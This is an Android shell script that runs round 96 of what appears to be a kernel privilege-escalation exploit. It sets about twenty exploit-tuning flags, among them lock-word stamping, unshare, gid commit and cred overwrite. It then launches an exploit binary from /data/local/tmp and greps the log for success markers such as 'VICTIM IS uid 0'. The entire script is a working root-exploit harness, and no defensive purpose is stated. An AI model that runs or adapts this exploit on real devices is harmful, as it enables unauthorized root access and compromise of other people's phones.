#!/system/bin/sh
# Round 96: cover the lock word with a second stamping pass (GLK_TWO_PASS=2),
# then U -> cred -> S.  The +0x1f8 fault is waiter->lock == 0 (see log §95.1).
BIN=/data/local/tmp/glkMJ
LOG=/data/local/tmp/l5_r98.log
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_GID_COMMIT=1
export GLK_SIGKICK=1
export GLK_SHIFT=4
export GLK_TWO_PASS=2
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round96 verdicts ==="
grep -a "stamp:" $LOG | tail -2
grep -a "L5 unshare:" $LOG
grep -a "gid commit:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG